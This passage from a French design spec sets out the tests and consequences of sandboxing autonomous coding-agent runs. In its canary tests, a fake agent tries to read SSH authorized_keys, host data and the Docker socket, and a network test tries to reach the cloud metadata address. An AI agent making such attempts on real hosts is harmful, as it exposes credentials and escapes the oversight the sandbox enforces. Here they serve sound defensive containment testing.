- **Canaris exécutables (`tests/sandbox.test.sh`)** : un faux agent (script) tente de lire `/tmp/.../sentinel`, `~/.ssh/authorized_keys`, `~/data`, le socket Docker, et d'écrire hors du worktree. Chaque tentative doit échouer avec `EACCES`/`EROFS`. Le test échoue si une tentative réussit.
- **Gate (`tests/sandbox-gate.test.sh`)** : une fixture `just check` qui lit le sentinelle ; `core.runGate` doit échouer et le stderr doit contenir le refus, pas le contenu du sentinelle.
- **Réseau (`tests/sandbox-network.test.sh`)** : faux proxy local ; `curl` vers un hôte non listé échoue, vers l'hôte listé passe ; `169.254.169.254` échoue.
- **Non-régression** : `just guard && just check` du kit, puis un run `ticket-to-pr` sur un dépôt jetable (sans modèle réel, avec un faux agent) qui produit une PR et dont les artefacts contiennent les logs de sentinelles.
- **Preuve `/verify`** : chaque ticket fournit ses artefacts dans `VERIFY_ARTIFACTS_DIR` (logs, codes de sortie, `ps` du wrapper, sortie de `bwrap --version`).

## Hors périmètre

- Modifier le harness, le guard, la configuration système du VPS, systemd ou installer un paquet : ce document est une spec, pas une implémentation.
- Choisir et installer bubblewrap/podman/firejail à la place de l'humain.
- Construire les holdouts eux-mêmes : la spec ne fournit que la frontière qui les rend valides.
- Remplacer T3 Code ou changer de moteur.
- Sandboxer les sessions interactives de l'humain (hors workflows) : la cible est le run autonome, pas la session de travail.
- La livraison (déploiement, promotion) : hors périmètre, ADR 0012/0013.

## Conséquences

- **+1 champ de contrat** (`sandbox`) dans `harness.json`, avec un défaut `none` qui préserve les projets existants.
- **+1 seam** (`harness/sandbox.ts`) et **+1 wrapper** (`scripts/agent-sandbox.sh`), sans dépendance dans `harness/` (ADR 0001).
- **+1 préflight** dans `resolveTicket` : un projet qui exige un sandbox indisponible échoue avant le worktree, avec un message actionnable.
- **+1 dette assumée** : le jeton du provider reste lisible par l'agent ; documenté et mesuré, pas caché.
- **Risque principal** : le point d'insertion T3. Le spike 06 est là pour le réduire avant d'écrire le wrapper ; si le spike échoue, le repli est le conteneur ou l'environnement lié, pas un shim non documenté.
- **Bénéfice** : les builds de nuit et les holdouts deviennent mesurables ; un agent ne peut plus lire les tests cachés ni les secrets de l'hôte, et le gate ne peut plus exécuter de code hors frontière.
